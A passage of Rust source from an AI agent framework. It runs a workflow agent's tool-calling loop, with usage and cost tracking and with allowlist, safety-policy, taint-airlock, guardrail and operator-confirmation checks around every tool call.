            let effective_model_label = if step_client.config().model != client.config().model {
                step_client.config().model.clone()
            } else {
                model_label
            };

            let tool_defs: Vec<ToolDefinition> = requested_tools
                .iter()
                .filter_map(|name| match registry.get(name) {
                    Some(tool) => Some(ToolDefinition {
                        def_type: "function".to_string(),
                        function: FunctionDefinition {
                            name: tool.name().to_string(),
                            description: tool.description().to_string(),
                            parameters: tool.schema(),
                        },
                    }),
                    None => {
                        tracing::warn!(
                            agent = %agent_label,
                            tool = %name,
                            "Workflow step requested unknown tool not found in ToolRegistry; skipping"
                        );
                        None
                    }
                })
                .collect();

            let mut messages = Vec::new();
            if let Some(sys_prompt) = runtime_ctx
                .as_ref()
                .and_then(|rt| rt.system_prompt.as_deref())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                messages.push(Message::system(sys_prompt));
            }
            messages.push(Message::user(request));

            let mut total_usage = LlmTokenUsage::default();
            let mut has_unmetered_rounds = false;
            let mut has_uncosted_rounds = false;
            let mut total_cost: Option<f64> = None;
            let mut executed_tool_calls: usize = 0;
            let mut verification_tracker =
                crate::swl::runtime::SwlToolVerificationTracker::with_shared_test_artifacts(
                    std::sync::Arc::clone(&policy.touched_test_artifacts),
                );
            let max_rounds = if tool_defs.is_empty() {
                1
            } else {
                resolve_workflow_tool_rounds(&step_client.config().agent)
            };

            let make_partial_output =
                |usage: LlmTokenUsage,
                 cost: Option<f64>,
                 unmetered: bool,
                 uncosted: bool,
                 verified_updates: std::collections::BTreeMap<String, VarValue>|
                 -> LlmCallOutput {
                    let mut partial = LlmCallOutput::text(String::new())
                        .with_model(effective_model_label.clone())
                        .with_reported_cost(cost)
                        .with_unmetered_rounds(unmetered)
                        .with_uncosted_rounds(uncosted)
                        .with_verified_state_updates(verified_updates);
                    if usage.known_tokens() > 0 {
                        partial = partial.with_usage(usage);
                    }
                    partial
                };
            let persist_partial =
                |usage: LlmTokenUsage,
                 cost: Option<f64>,
                 unmetered: bool,
                 uncosted: bool,
                 tracker: &crate::swl::runtime::SwlToolVerificationTracker| {
                    if let Some(ref rt) = runtime_ctx {
                        *rt.partial_llm_attempt
                            .lock()
                            .unwrap_or_else(|e| e.into_inner()) = Some(make_partial_output(
                            usage,
                            cost,
                            unmetered,
                            uncosted,
                            tracker.state_updates(&agent_label),
                        ));
                    }
                };
            let fail_with_partial = |err: anyhow::Error,
                                     usage: LlmTokenUsage,
                                     cost: Option<f64>,
                                     unmetered: bool,
                                     uncosted: bool,
                                     tracker: &crate::swl::runtime::SwlToolVerificationTracker|
             -> anyhow::Error {
                persist_partial(usage, cost, unmetered, uncosted, tracker);
                let updates = tracker.state_updates(&agent_label);
                if usage.known_tokens() > 0 || cost.is_some() || !updates.is_empty() {
                    crate::orchestration::workflows::WorkflowLlmCallError::new(
                        make_partial_output(usage, cost, unmetered, uncosted, updates),
                        err,
                    )
                    .into()
                } else {
                    err
                }
            };

            for round in 0..max_rounds {
                crate::observability::telemetry::increment_api_requests();

                let is_final_tool_round = !tool_defs.is_empty() && round + 1 >= max_rounds;
                if is_final_tool_round {
                    messages.push(Message::user(
                        "Final round: tools are now disabled. Do not output tool calls; synthesize your final response strictly from the tool results already gathered.",
                    ));
                }

                let send_tools = if !tool_defs.is_empty() && !is_final_tool_round {
                    Some(tool_defs.clone())
                } else {
                    None
                };

                let started = std::time::Instant::now();
                let attempts_before = step_client.usage_attempts().len();
                let response = step_client
                    .chat_with_meta(
                        messages.clone(),
                        send_tools,
                        crate::api::ThinkingMode::Enabled,
                    )
                    .await;
                let latency_ms = started.elapsed().as_secs_f64() * 1000.0;

                let (response, meta) = match response {
                    Ok((response, meta)) => {
                        let attempts_after = step_client.usage_attempts();
                        let completed_wire_attempts: Vec<_> = attempts_after
                            .get(attempts_before..)
                            .unwrap_or(&[])
                            .iter()
                            .filter(|a| matches!(a.outcome, crate::api::AttemptOutcome::Completed))
                            .collect();
                        let round_provider_complete =
                            meta.is_w5_cap_complete(&response.usage, &completed_wire_attempts);

                        let prompt_u64 = response.usage.prompt_tokens as u64;
                        let completion_u64 = response.usage.completion_tokens as u64;
                        let booked_total_u64 = if round_provider_complete {
                            response.usage.total_tokens as u64
                        } else {
                            (response.usage.total_tokens as u64)
                                .max(prompt_u64.saturating_add(completion_u64))
                        };
                        let round_usage = LlmTokenUsage {
                            prompt_tokens: prompt_u64,
                            completion_tokens: completion_u64,
                            total_tokens: booked_total_u64,
                        };
                        let prompt_tokens = round_usage.prompt_tokens;
                        let completion_tokens = round_usage.completion_tokens;
                        let total_tokens = round_usage.total_tokens;
                        let reported_cost_usd = response.usage.cost;

                        if round_usage.known_tokens() > 0 {
                            total_usage.prompt_tokens =
                                total_usage.prompt_tokens.saturating_add(prompt_tokens);
                            total_usage.completion_tokens = total_usage
                                .completion_tokens
                                .saturating_add(completion_tokens);
                            total_usage.total_tokens =
                                total_usage.total_tokens.saturating_add(total_tokens);
                        }
                        if !round_provider_complete {
                            has_unmetered_rounds = true;
                        }
                        match reported_cost_usd {
                            Some(cost) if cost.is_finite() && cost >= 0.0 => {
                                *total_cost.get_or_insert(0.0) += cost;
                            }
                            _ => {
                                has_uncosted_rounds = true;
                            }
                        }
                        persist_partial(
                            total_usage,
                            total_cost,
                            has_unmetered_rounds,
                            has_uncosted_rounds,
                            &verification_tracker,
                        );

                        tracing::info!(
                            model = %effective_model_label,
                            agent = %agent_label,
                            round,
                            latency_ms,
                            prompt_tokens,
                            completion_tokens,
                            total_tokens,
                            round_provider_complete,
                            ?reported_cost_usd,
                            "workflow llm request completed"
                        );
                        (response, meta)
                    }
                    Err(err) => {
                        crate::observability::telemetry::increment_api_errors();
                        tracing::warn!(
                            model = %effective_model_label,
                            agent = %agent_label,
                            round,
                            latency_ms,
                            error = %err,
                            "workflow llm request failed"
                        );
                        has_unmetered_rounds = true;
                        has_uncosted_rounds = true;
                        let _ =
                            crate::workflows::record_current_workflow_llm_round_cost(None, false);
                        return Err(fail_with_partial(
                            err,
                            total_usage,
                            total_cost,
                            has_unmetered_rounds,
                            has_uncosted_rounds,
                            &verification_tracker,
                        ));
                    }
                };

                // Extract tool calls on every round (including the final round)
                // so unconsumed final-round native or XML tool calls fail cleanly
                // instead of leaking raw `<tool>` XML as assistant output.
                let extracted_calls: Vec<ToolCall> = if !tool_defs.is_empty() {
                    if let Some(choice) = response.choices.first() {
                        if let Some(native_calls) =
                            choice.message.tool_calls.as_ref().filter(|c| !c.is_empty())
                        {
                            native_calls.clone()
                        } else {
                            let text = choice.message.content.text_all();
                            let parse_source = if !text.trim().is_empty() {
                                text.as_str()
                            } else {
                                choice
                                    .reasoning_content
                                    .as_deref()
                                    .or(choice.message.reasoning_content.as_deref())
                                    .unwrap_or("")
                            };
                            let parsed = crate::tool_parser::parse_tool_calls(parse_source);
                            parsed
                                .tool_calls
                                .into_iter()
                                .enumerate()
                                .map(|(idx, tc)| ToolCall {
                                    id: format!("swl-call-{round}-{idx}"),
                                    call_type: "function".to_string(),
                                    function: ToolFunction {
                                        name: tc.tool_name,
                                        arguments: tc.arguments.to_string(),
                                    },
                                })
                                .collect()
                        }
                    } else {
                        Vec::new()
                    }
                } else {
                    Vec::new()
                };

                let round_reported_cost = response.usage.cost;

                if extracted_calls.is_empty() {
                    if let Err(stop_reason) =
                        crate::workflows::record_current_workflow_llm_round_cost(
                            round_reported_cost,
                            false,
                        )
                    {
                        return Err(fail_with_partial(
                            anyhow::Error::new(stop_reason),
                            total_usage,
                            total_cost,
                            has_unmetered_rounds,
                            has_uncosted_rounds,
                            &verification_tracker,
                        ));
                    }
                    if executed_tool_calls == 0 {
                        for def in &step_guards {
                            if matches!(
                                def.guardrail_type,
                                GuardrailType::PreTool | GuardrailType::PostTool
                            ) && matches!(def.on_violation, ViolationAction::Block)
                            {
                                return Err(fail_with_partial(
                                    anyhow::anyhow!(
                                        "SWL agent '{}' blocked: step {} guardrail '{}' never evaluated because zero tool calls ran",
                                        agent_label,
                                        def.guardrail_type,
                                        def.name
                                    ),
                                    total_usage,
                                    total_cost,
                                    has_unmetered_rounds,
                                    has_uncosted_rounds,
                                    &verification_tracker,
                                ));
                            }
                        }
                    }
                    let mut out = workflow_llm_output_from_response_with_meta(response, &meta)
                        .map_err(|err| {
                            fail_with_partial(
                                err,
                                total_usage,
                                total_cost,
                                has_unmetered_rounds,
                                has_uncosted_rounds,
                                &verification_tracker,
                            )
                        })?;
                    out.usage = (total_usage.known_tokens() > 0).then_some(total_usage);
                    out = out
                        .with_unmetered_rounds(has_unmetered_rounds)
                        .with_uncosted_rounds(has_uncosted_rounds)
                        .with_tool_calls(executed_tool_calls)
                        .with_verified_state_updates(
                            verification_tracker.state_updates(&agent_label),
                        );
                    out.cost_usd = total_cost;
                    return Ok(out);
                }

                if let Err(stop_reason) = crate::workflows::record_current_workflow_llm_round_cost(
                    round_reported_cost,
                    true,
                ) {
                    return Err(fail_with_partial(
                        anyhow::Error::new(stop_reason),
                        total_usage,
                        total_cost,
                        has_unmetered_rounds,
                        has_uncosted_rounds,
                        &verification_tracker,
                    ));
                }

                if round + 1 >= max_rounds {
                    return Err(fail_with_partial(
                        anyhow::anyhow!(
                            "SWL agent '{}' exceeded max tool rounds ({})",
                            agent_label,
                            max_rounds
                        ),
                        total_usage,
                        total_cost,
                        has_unmetered_rounds,
                        has_uncosted_rounds,
                        &verification_tracker,
                    ));
                }

                // Append assistant message with tool_calls
                let assistant_text = response
                    .choices
                    .first()
                    .map(|c| c.message.content.text_all())
                    .unwrap_or_default();
                let mut assistant_msg = Message::assistant(assistant_text);
                assistant_msg.tool_calls = Some(extracted_calls.clone());
                messages.push(assistant_msg);

                // Execute each requested tool call against the allowlist, safety checker,
                // and SWL PreTool/PostTool guardrails.
                for mut call in extracted_calls {
                    let tool_name = call.function.name.clone();
                    let tool_output = if !requested_tools.iter().any(|t| t == &tool_name) {
                        serde_json::json!({
                            "error": format!(
                                "Tool '{}' is not permitted for SWL agent '{}' (allowed: {})",
                                tool_name,
                                agent_label,
                                requested_tools.join(", ")
                            )
                        })
                        .to_string()
                    } else {
                        match parse_workflow_tool_arguments(&tool_name, &call.function.arguments) {
                            Err(parse_err) => {
                                tracing::warn!(
                                    agent = %agent_label,
                                    tool = %tool_name,
                                    error = %parse_err,
                                    "SWL agent emitted malformed tool arguments"
                                );
                                serde_json::json!({ "error": parse_err }).to_string()
                            }
                            Ok(args) => {
                                call.function.arguments = args.to_string();
                                if let Some(tool) = registry.get(&tool_name) {
                                    if let Err(schema_err) =
                                        crate::tools::validate_tool_arguments_schema(
                                            &tool_name,
                                            &tool.schema(),
                                            &args,
                                        )
                                    {
                                        tracing::warn!(
                                            agent = %agent_label,
                                            tool = %tool_name,
                                            error = %schema_err,
                                            "Workflow agent tool call failed schema validation"
                                        );
                                        messages.push(Message::tool(
                                            serde_json::json!({ "error": schema_err.to_string() })
                                                .to_string(),
                                            call.id,
                                        ));
                                        continue;
                                    }
                                }
                                let current_taint = policy
                                    .session_taint
                                    .read()
                                    .unwrap_or_else(|e| e.into_inner())
                                    .clone();
                                match crate::safety::taint_airlock::evaluate_pre_tool_policy(
                                    &checker,
                                    &registry,
                                    &current_taint,
                                    &call,
                                ) {
                                    Err(crate::safety::taint_airlock::PreToolPolicyDenial::Safety(
                                        e,
                                    )) => {
                                        tracing::warn!(
                                            agent = %agent_label,
                                            tool = %tool_name,
                                            error = %e,
                                            "SWL agent tool call blocked by safety policy"
                                        );
                                        serde_json::json!({
                                            "error": format!("Safety policy blocked tool '{}': {}", tool_name, e)
                                        })
                                        .to_string()
                                    }
                                    Err(
                                        crate::safety::taint_airlock::PreToolPolicyDenial::TaintAirlock {
                                            tool_name: blocked_tool,
                                            reason,
                                        },
                                    ) => {
                                        tracing::warn!(
                                            agent = %agent_label,
                                            tool = %blocked_tool,
                                            reason = %reason,
                                            "SWL agent tool call blocked by session taint airlock"
                                        );
                                        serde_json::json!({
                                            "error": format!("Safety policy blocked tool '{}': {}", blocked_tool, reason)
                                        })
                                        .to_string()
                                    }
                                    Ok(tool_meta) => {
                                        let pre_ctx = build_tool_guardrail_context(
                                            runtime_ctx.as_ref(),
                                            &agent_label,
                                            &tool_name,
                                            &call.function.arguments,
                                        );

                                        let pre_summary = enforcer
                                            .check(GuardrailType::PreTool, &pre_ctx)
                                            .await
                                            .map_err(|e| {
                                                fail_with_partial(
                                                    anyhow::anyhow!(
                                                        "PreTool guardrail evaluation error on tool '{}': {}",
                                                        tool_name,
                                                        e
                                                    ),
                                                    total_usage,
                                                    total_cost,
                                                    has_unmetered_rounds,
                                                    has_uncosted_rounds,
                                                    &verification_tracker,
                                                )
                                            })?;
                                        if pre_summary.should_block() {
                                            return Err(fail_with_partial(
                                                anyhow::anyhow!(
                                                    "Tool '{}' blocked by pre_tool guardrail: {}",
                                                    tool_name,
                                                    format_guardrail_block_reason(&pre_summary)
                                                ),
                                                total_usage,
                                                total_cost,
                                                has_unmetered_rounds,
                                                has_uncosted_rounds,
                                                &verification_tracker,
                                            ));
                                        }
                                        if pre_summary.failed > 0 || pre_summary.errors > 0 {
                                            tracing::warn!(
                                                agent = %agent_label,
                                                tool = %tool_name,
                                                reason = %format_guardrail_block_reason(&pre_summary),
                                                "PreTool guardrail warning"
                                            );
                                        }

                                        for def in step_guards.iter().filter(|d| {
                                            matches!(d.guardrail_type, GuardrailType::PreTool)
                                        }) {
                                            let step_summary =
                                                enforcer.check_single(def, &pre_ctx).await;
                                            if step_summary.should_block() {
                                                return Err(fail_with_partial(
                                                    anyhow::anyhow!(
                                                        "Tool '{}' blocked by step pre_tool guardrail '{}': {}",
                                                        tool_name,
                                                        def.name,
                                                        format_guardrail_block_reason(&step_summary)
                                                    ),
                                                    total_usage,
                                                    total_cost,
                                                    has_unmetered_rounds,
                                                    has_uncosted_rounds,
                                                    &verification_tracker,
                                                ));
                                            }
                                            if step_summary.failed > 0 || step_summary.errors > 0 {
                                                tracing::warn!(
                                                    agent = %agent_label,
                                                    tool = %tool_name,
                                                    guard = %def.name,
                                                    reason = %format_guardrail_block_reason(&step_summary),
                                                    "Step PreTool guardrail warning"
                                                );
                                            }
                                        }

                                        let confirmation_decision = {
                                            let grants = policy
                                                .permission_store
                                                .read()
                                                .unwrap_or_else(|e| e.into_inner());
                                            crate::safety::taint_airlock::evaluate_tool_confirmation_policy(
                                                step_client.config(),
                                                &checker,
                                                &registry,
                                                &policy.yolo_manager,
                                                &grants,
                                                true,
                                                &tool_name,
                                                &args,
                                            )
                                        };
                                        let confirmation_refusal = match confirmation_decision {
                                            crate::safety::taint_airlock::ConfirmationPolicyDecision::Allow { .. } => None,
                                            crate::safety::taint_airlock::ConfirmationPolicyDecision::Block { reason } => {
                                                Some(reason)
                                            }
                                            crate::safety::taint_airlock::ConfirmationPolicyDecision::Prompt { reason } => {
                                                let approved = policy
                                                    .approval_callback
                                                    .as_ref()
                                                    .is_some_and(|cb| cb(&tool_name, &args));
                                                if approved {
                                                    None
                                                } else {
                                                    Some(reason.unwrap_or_else(|| {
                                                        format!(
                                                            "Tool '{}' requires operator confirmation in {} mode (authorize via PermissionStore, approval callback, or ExecutionMode::Yolo)",
                                                            tool_name,
                                                            step_client.config().execution_mode
                                                        )
                                                    }))
                                                }
                                            }
                                        };
                                        if let Some(refusal_reason) = confirmation_refusal {
                                            tracing::warn!(
                                                agent = %agent_label,
                                                tool = %tool_name,
                                                reason = %refusal_reason,
                                                "SWL agent tool call blocked by confirmation/hard-floor policy"
                                            );
                                            serde_json::json!({
                                                "error": format!(
                                                    "Safety policy blocked tool '{}': {}",
                                                    tool_name, refusal_reason
                                                )
                                            })
                                            .to_string()
                                        } else if registry.get(&tool_name).is_none() {
                                            serde_json::json!({
                                                "error": format!("Unknown tool: {}", tool_name)
                                            })
                                            .to_string()
                                        } else {
                                            if let Err(stop_reason) = crate::workflows::try_reserve_current_workflow_tool_call() {
                                                return Err(fail_with_partial(
                                                    anyhow::Error::new(stop_reason),
                                                    total_usage,
                                                    total_cost,
                                                    has_unmetered_rounds,
                                                    has_uncosted_rounds,
                                                    &verification_tracker,
                                                ));
                                            }
                                            executed_tool_calls += 1;
                                            let exec_outcome =
                                                registry.execute_any(&tool_name, args.clone()).await;
                                            verification_tracker.record_tool_execution(
                                                &tool_name,
                                                &args,
                                                exec_outcome.as_ref().ok(),
                                            );
                                            persist_partial(
                                                total_usage,
                                                total_cost,
                                                has_unmetered_rounds,
                                                has_uncosted_rounds,
                                                &verification_tracker,
                                            );
                                            let active_ws =
                                                crate::tools::workspace_root::current_path();
                                            let ws_root = crate::safety::taint_airlock::derive_effective_taint_workspace_root(
                                                &active_ws,
                                                checker.safety_config(),
                                            );
                                            let post_outcome = match &exec_outcome {
                                                Ok(val) => {
                                                    let raw_ok = crate::agent::tool_dispatch::tool_result_value_indicates_success(val)
                                                        || crate::safety::taint_airlock::tool_result_carries_read_content(
                                                            &tool_name,
                                                            val,
                                                        );
                                                    crate::safety::taint_airlock::PostToolOutcome::ExecutedCompleted {
                                                        raw_success: raw_ok,
                                                        effective_success: raw_ok,
                                                    }
                                                }
                                                Err(err) => {
                                                    crate::safety::taint_airlock::PostToolOutcome::ExecutedFailed(
                                                        crate::safety::taint_airlock::ExecutedFailureKind::from_anyhow_error(err),
                                                    )
                                                }
                                            };
                                            let active_taint = {
                                                let mut guard = policy
                                                    .session_taint
                                                    .write()
                                                    .unwrap_or_else(|e| e.into_inner());
                                                let mut changed = crate::safety::taint_airlock::record_post_tool_taint_outcome(
                                                    &mut guard,
                                                    &tool_name,
                                                    &call.function.arguments,
                                                    &ws_root,
                                                    &tool_meta,
                                                    post_outcome,
                                                );
                                                if let Ok(ref val) = exec_outcome {
                                                    changed |= crate::safety::taint_airlock::record_visual_or_ui_tree_injection_taint_value(
                                                        &mut guard,
                                                        &tool_name,
                                                        val,
                                                    );
                                                }
                                                if changed {
                                                    crate::supervision::run_supervisor::record_current_subagent_taint(&guard);
                                                }
                                                guard.clone()
                                            };

                                            let raw_result_str = match exec_outcome {
                                                Ok(val) => val.to_string(),
                                                Err(err) => serde_json::json!({
                                                    "error": format!("Tool '{}' execution failed: {}", tool_name, err)
                                                })
                                                .to_string(),
                                            };
                                            let result_str = if active_taint.is_tainted()
                                                && !crate::config::is_local_endpoint(
                                                    &step_client.config().endpoint,
                                                )
                                                && crate::safety::taint_airlock::payload_contains_inline_image(
                                                    &raw_result_str,
                                                )
                                            {
                                                crate::safety::taint_airlock::format_inline_image_airlock_refusal(
                                                    &active_taint,
                                                    &tool_name,
                                                )
                                            } else {
                                                raw_result_str
                                            };

                                            let post_ctx = pre_ctx.with_tool_output(&result_str);
                                            let post_summary = enforcer
                                                .check(GuardrailType::PostTool, &post_ctx)
                                                .await
                                                .map_err(|e| {
                                                    fail_with_partial(
                                                        anyhow::anyhow!(
                                                            "PostTool guardrail evaluation error on tool '{}': {}",
                                                            tool_name,
                                                            e
                                                        ),
                                                        total_usage,
                                                        total_cost,
                                                        has_unmetered_rounds,
                                                        has_uncosted_rounds,
                                                        &verification_tracker,
                                                    )
                                                })?;
                                            if post_summary.should_block() {
                                                return Err(fail_with_partial(
                                                    anyhow::anyhow!(
                                                        "Tool '{}' output blocked by post_tool guardrail: {}",
                                                        tool_name,
                                                        format_guardrail_block_reason(&post_summary)
                                                    ),
                                                    total_usage,
                                                    total_cost,
                                                    has_unmetered_rounds,
                                                    has_uncosted_rounds,
                                                    &verification_tracker,
                                                ));
                                            }
                                            if post_summary.failed > 0 || post_summary.errors > 0 {
                                                tracing::warn!(
                                                    agent = %agent_label,
                                                    tool = %tool_name,
                                                    reason = %format_guardrail_block_reason(&post_summary),
                                                    "PostTool guardrail warning"
                                                );
                                            }

                                            for def in step_guards.iter().filter(|d| {
                                                matches!(d.guardrail_type, GuardrailType::PostTool)
                                            }) {
                                                let step_summary =
                                                    enforcer.check_single(def, &post_ctx).await;
                                                if step_summary.should_block() {
                                                    return Err(fail_with_partial(
                                                        anyhow::anyhow!(
                                                            "Tool '{}' output blocked by step post_tool guardrail '{}': {}",
                                                            tool_name,
                                                            def.name,
                                                            format_guardrail_block_reason(&step_summary)
                                                        ),
                                                        total_usage,
                                                        total_cost,
                                                        has_unmetered_rounds,
                                                        has_uncosted_rounds,
                                                        &verification_tracker,
                                                    ));
                                                }
                                                if step_summary.failed > 0
                                                    || step_summary.errors > 0
                                                {
                                                    tracing::warn!(
                                                        agent = %agent_label,
                                                        tool = %tool_name,
                                                        guard = %def.name,
                                                        reason = %format_guardrail_block_reason(&step_summary),
                                                        "Step PostTool guardrail warning"
                                                    );
                                                }
                                            }

                                            let sanitized =
                                                crate::safety::source_context::sanitize_tool_context(
                                                    &tool_name,
                                                    &call.function.arguments,
                                                    &result_str,
                                                    true,
                                                )
                                                .content;

                                            let next_round_has_tools =
                                                !tool_defs.is_empty() && (round + 2 < max_rounds);
                                            let remaining_room =
                                                crate::agent::tool_dispatch::swl_tool_result_token_budget(
                                                    &messages,
                                                    next_round_has_tools.then_some(tool_defs.as_slice()),
                                                    &call.id,
                                                    step_client.config().context_length,
                                                    step_client.config().max_tokens,
                                                );
                                            let spill_budget = remaining_room.max(256);
                                            if tool_name == "file_read"
                                                && crate::agent::tool_dispatch::is_tool_results_spill_path(
                                                    &call.function.arguments,
                                                )
                                            {
                                                crate::agent::tool_dispatch::format_spill_read_for_context(
                                                    &call.function.arguments,
                                                    &sanitized,
                                                    spill_budget,
                                                )
                                                .unwrap_or(sanitized)
                                            } else {
                                                let est =
                                                    crate::token_count::estimate_content_tokens(&sanitized);
                                                if est > remaining_room {
                                                    crate::agent::tool_dispatch::summarize_and_spill_with_budget(
                                                        &tool_name,
                                                        &call.id,
                                                        &sanitized,
                                                        est,
                                                        spill_budget,
                                                    )
                                                    .await
                                                } else {
                                                    sanitized
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    };
                    messages.push(Message::tool(tool_output, call.id));
                }
            }

            Err(fail_with_partial(
                anyhow::anyhow!(
                    "SWL agent '{}' exceeded max tool rounds ({})",
                    agent_label,
                    max_rounds
                ),
                total_usage,
                total_cost,
                has_unmetered_rounds,
                has_uncosted_rounds,
                &verification_tracker,
            ))
        })
    })
}

/// Parse tool arguments for an SWL workflow agent tool call.
///
/// Empty or JSON `null` arguments normalize to `{}`; malformed JSON or
/// non-object JSON values (arrays, numbers, booleans, strings) return `Err`
/// rather than silently coercing to `{}` and running the tool with default
/// arguments.
pub(crate) fn parse_workflow_tool_arguments(
    tool_name: &str,
    raw_arguments: &str,
) -> std::result::Result<serde_json::Value, String> {
    let trimmed = raw_arguments.trim();
    if trimmed.is_empty() {
        return Ok(serde_json::json!({}));
    }
    match serde_json::from_str::<serde_json::Value>(trimmed) {
        Ok(serde_json::Value::Object(map)) => Ok(serde_json::Value::Object(map)),
        Ok(serde_json::Value::Null) => Ok(serde_json::json!({})),
        Ok(other) => {
            let kind = match other {
                serde_json::Value::Array(_) => "array",
                serde_json::Value::Bool(_) => "boolean",
                serde_json::Value::Number(_) => "number",
                serde_json::Value::String(_) => "string",
                _ => "non-object",
            };
            Err(format!(
                "Invalid arguments for tool '{}': expected JSON object, got {}",
                tool_name, kind
            ))
        }
        Err(err) => Err(format!(
            "Invalid JSON arguments for tool '{}': {}",
            tool_name, err
        )),
    }
}

/// Build a [`ToolHandler`](crate::workflows::ToolHandler) that dispatches Tool
/// steps to the real [`ToolRegistry`] behind the safety gate.
///
/// The handler converts the `HashMap<String, String>` args from the workflow
/// engine into a `serde_json::Value::Object` and returns a future that
/// `.await`s the registry's async `execute_any` call natively (no
/// `block_in_place` bridge), so the workflow step timeout can preempt it.
///
/// `execute_any` is used (instead of `execute`) so that deferred tools — which
/// are common in workflow scripts (e.g. `git_status`, `cargo_test`) — are also
/// reachable without requiring an explicit activation step.
#[cfg_attr(not(test), allow(dead_code))]
pub(crate) fn build_workflow_tool_handler(
    safety_config: &crate::config::SafetyConfig,
) -> crate::workflows::ToolHandler {
    build_workflow_tool_handler_with_computer(safety_config, None)
}

#[cfg_attr(not(test), allow(dead_code))]
pub(crate) fn build_workflow_tool_handler_with_computer(
    safety_config: &crate::config::SafetyConfig,
    computer_config: Option<&crate::config::ComputerConfig>,
) -> crate::workflows::ToolHandler {
    let policy_cfg = Config {
        safety: safety_config.clone(),
        computer: computer_config.cloned().unwrap_or_default(),
        execution_mode: crate::config::ExecutionMode::Yolo,
        ..Default::default()
    };
    let policy = WorkflowToolPolicyState::from_config(&policy_cfg);
    build_workflow_tool_handler_with_policy(&policy_cfg, policy)
}

pub(crate) fn build_workflow_tool_handler_with_policy(
    config: &Config,
    policy: WorkflowToolPolicyState,
) -> crate::workflows::ToolHandler {
    use std::collections::HashMap;
    use std::sync::Arc;

    // Build the registry with the same safety + computer config + SubagentTool taint handle.
    let registry = Arc::new(build_workflow_tool_registry(
        config,
        &config.safety,
        &policy,
    ));
    // The registry's execute_any is raw dispatch; the POLICY decision belongs
    // here at the front door. Build the same central checker the main agent
    // uses so a call rejected in chat is rejected in a workflow (review
    // finding: workflow tool steps bypassed the primary safety gate).
    let checker = Arc::new(crate::safety::checker::SafetyChecker::new(&config.safety));
    let policy_config = Arc::new(config.clone());

    Box::new(move |tool_name: &str, args: &HashMap<String, String>| {
        let registry = Arc::clone(&registry);
        let checker = Arc::clone(&checker);
        let policy_config = Arc::clone(&policy_config);
        let policy = policy.clone();
        let tool_name = tool_name.to_string();
        let args = args.clone();

        Box::pin(async move {
            // Convert HashMap<String, String> → serde_json::Value::Object
            let mut json_map = serde_json::Map::new();
            for (k, v) in &args {
                // Try to parse each value as JSON first (so numbers/bools/arrays
                // pass through correctly); fall back to a plain string.
                let parsed = serde_json::from_str::<serde_json::Value>(v)
                    .unwrap_or(serde_json::Value::String(v.clone()));
                json_map.insert(k.clone(), parsed);
            }
            let input = serde_json::Value::Object(json_map);

            if let Some(tool) = registry.get(&tool_name) {
                crate::tools::validate_tool_arguments_schema(&tool_name, &tool.schema(), &input)?;
            }

            // Central safety + session taint airlock gate — identical to Agent and SwlRuntime.
            let call = crate::api::types::ToolCall {
                id: format!("workflow-{tool_name}"),
                call_type: "function".to_string(),
                function: crate::api::types::ToolFunction {
                    name: tool_name.clone(),
                    arguments: input.to_string(),
                },
            };
            let current_taint = policy
                .session_taint
                .read()
                .unwrap_or_else(|e| e.into_inner())
                .clone();
            let tool_meta = match crate::safety::taint_airlock::evaluate_pre_tool_policy(
                &checker,
                &registry,
                &current_taint,
                &call,
            ) {
                Ok(meta) => meta,
                Err(crate::safety::taint_airlock::PreToolPolicyDenial::Safety(e)) => {
                    tracing::warn!(tool = %tool_name, error = %e, "workflow tool step blocked by safety policy");
                    return Err(e.into());
                }
                Err(crate::safety::taint_airlock::PreToolPolicyDenial::TaintAirlock {
                    tool_name: blocked_tool,
                    reason,
                }) => {
                    tracing::warn!(tool = %blocked_tool, reason = %reason, "workflow tool step blocked by session taint airlock");
                    return Err(crate::errors::SafetyError::BlockedCommand {
                        command: blocked_tool,
                        reason,
                    }
                    .into());
                }
            };

            let confirmation_decision = {
                let grants = policy
                    .permission_store
                    .read()
                    .unwrap_or_else(|e| e.into_inner());
                crate::safety::taint_airlock::evaluate_tool_confirmation_policy(
                    &policy_config,
                    &checker,
                    &registry,
                    &policy.yolo_manager,
                    &grants,
                    true,
                    &tool_name,
                    &input,
                )
            };
            match confirmation_decision {
                crate::safety::taint_airlock::ConfirmationPolicyDecision::Allow { .. } => {}
                crate::safety::taint_airlock::ConfirmationPolicyDecision::Block { reason } => {
                    tracing::warn!(tool = %tool_name, reason = %reason, "workflow tool step blocked by hard-floor policy");
                    return Err(crate::errors::SafetyError::BlockedCommand {
                        command: tool_name,
                        reason,
                    }
                    .into());
                }
                crate::safety::taint_airlock::ConfirmationPolicyDecision::Prompt { reason } => {
                    let approved = policy
                        .approval_callback
                        .as_ref()
                        .is_some_and(|cb| cb(&tool_name, &input));
                    if !approved {
                        let detail = reason.unwrap_or_else(|| {
                            format!(
                                "Tool '{}' requires operator confirmation in {} mode (authorize via PermissionStore, approval callback, or ExecutionMode::Yolo)",
                                tool_name, policy_config.execution_mode
                            )
                        });
                        tracing::warn!(tool = %tool_name, reason = %detail, "workflow tool step refused without operator confirmation");
                        return Err(crate::errors::SafetyError::BlockedCommand {
                            command: tool_name,
                            reason: detail,
                        }
                        .into());
                    }
                }
            }

            if registry.get(&tool_name).is_none() {
                return Err(anyhow::anyhow!("Unknown tool: {}", tool_name));
            }

            tracing::info!(
                tool = %tool_name,
                args = ?input,
                "workflow tool_handler dispatching to ToolRegistry"
            );

            // Native async dispatch — no block_in_place bridge, so the
            // workflow's select! timeout can actually preempt this step.
            let result = registry.execute_any(&tool_name, input).await;

            let active_ws = crate::tools::workspace_root::current_path();
            let ws_root = crate::safety::taint_airlock::derive_effective_taint_workspace_root(
                &active_ws,
                checker.safety_config(),
            );
            let post_outcome = match &result {
                Ok(val) => {
                    let raw_ok =
                        crate::agent::tool_dispatch::tool_result_value_indicates_success(val)
                            || crate::safety::taint_airlock::tool_result_carries_read_content(
                                &tool_name, val,
                            );
                    crate::safety::taint_airlock::PostToolOutcome::ExecutedCompleted {
                        raw_success: raw_ok,
                        effective_success: raw_ok,
                    }
                }
                Err(err) => crate::safety::taint_airlock::PostToolOutcome::ExecutedFailed(
                    crate::safety::taint_airlock::ExecutedFailureKind::from_anyhow_error(err),
                ),
            };
            let active_taint = {
                let mut guard = policy
                    .session_taint
                    .write()
                    .unwrap_or_else(|e| e.into_inner());
                let mut changed = crate::safety::taint_airlock::record_post_tool_taint_outcome(
                    &mut guard,
                    &tool_name,
                    &call.function.arguments,
                    &ws_root,
                    &tool_meta,
                    post_outcome,
                );
                if let Ok(ref val) = result {
